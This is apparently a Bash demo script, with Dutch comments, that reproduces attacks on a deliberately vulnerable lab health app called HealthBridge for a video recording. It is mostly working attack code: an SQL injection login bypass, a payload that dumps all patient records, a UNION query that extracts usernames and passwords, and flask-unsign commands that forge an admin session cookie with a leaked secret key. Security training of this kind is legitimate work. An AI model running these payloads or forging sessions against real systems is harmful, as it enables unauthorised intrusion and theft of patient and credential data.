#!/usr/bin/env bash
# =============================================================================
# 08_demo_reproductie.sh — HealthBridge SQL injection demo (reproduceerbaar)
# -----------------------------------------------------------------------------
# Doel: de SQL-injection-aanvallen uit de demo betrouwbaar reproduceren via
#       HTTP-requests, zodat ze tijdens de video-opname of als backup werken.
#
# ALLEEN voor de eigen HealthBridge-labomgeving. Draai dit niet tegen systemen
# die je niet mag testen.
#
# Gebruik:
#   ./08_demo_reproductie.sh                       # tegen de live Azure-app
#   BASE_URL=http://localhost:8080 ./08_demo_reproductie.sh   # lokaal
# =============================================================================
set -euo pipefail

BASE_URL="${BASE_URL:-https://healthbridge-lab-app.azurewebsites.net}"
COOKIE_JAR="$(mktemp)"
trap 'rm -f "$COOKIE_JAR"' EXIT

line() { printf '\n\033[1;36m==> %s\033[0m\n' "$1"; }
ok()   { printf '\033[1;32m[OK]\033[0m %s\n' "$1"; }

line "Doelwit: $BASE_URL"
line "0. Bereikbaarheid controleren"
code="$(curl -s -o /dev/null -w '%{http_code}' -L --max-time 20 "$BASE_URL/")"
echo "HTTP-status homepage: $code"
[ "$code" = "200" ] && ok "App is bereikbaar" || { echo "App niet bereikbaar — stop."; exit 1; }

# -----------------------------------------------------------------------------
line "1. SQL injection — login bypass (OWASP A03 / CWE-89 / T1190)"
echo "    Payload username: ' OR '1'='1' --"
curl -s -c "$COOKIE_JAR" -L --max-time 20 \
  --data-urlencode "username=' OR '1'='1' --" \
  --data-urlencode "password=willekeurig" \
  "$BASE_URL/login" | grep -iqE "dashboard|patient|welkom|uitloggen|logout" \
  && ok "Login bypass geslaagd — ingelogd zonder geldig wachtwoord" \
  || echo "    (controleer handmatig in de browser; respons hierboven)"

# -----------------------------------------------------------------------------
line "2. SQL injection — data dump (alle patiëntrecords)"
echo "    Payload search: ' OR '1'='1"
curl -s -b "$COOKIE_JAR" -L --max-time 20 -G \
  --data-urlencode "search=' OR '1'='1" \
  "$BASE_URL/search" | grep -ciE "<tr|patient|diagnose" \
  | xargs -I{} echo "    Rijen/patiënt-hits in respons: {}"

# -----------------------------------------------------------------------------
line "3. SQL injection — UNION dump van de users-tabel (wachtwoorden)"
echo "    Payload: ' UNION SELECT username,password,3,4,5 FROM users--"
curl -s -b "$COOKIE_JAR" -L --max-time 20 -G \
  --data-urlencode "search=' UNION SELECT username,password,3,4,5 FROM users--" \
  "$BASE_URL/search" | grep -ciE "admin|peeters|<tr" \
  | xargs -I{} echo "    Mogelijke user/credential-hits: {}"

# -----------------------------------------------------------------------------
line "4. Session forgery (handmatig — vereist flask-unsign)"
cat <<'EOF'
    # Decodeer je eigen sessiecookie:
    flask-unsign --decode --cookie '<cookie uit DevTools>'
    # Forge een admin-sessie met het gelekte secret:
    flask-unsign --sign --secret 'healthbridge2024' --cookie '{"user": "admin", "_fresh": true}'
    # Plak de output als 'session'-cookie in DevTools -> refresh -> admin.
EOF

line "Klaar. Dit reproduceert de aanvallen uit docs/demo-guide.md en het opname-draaiboek."
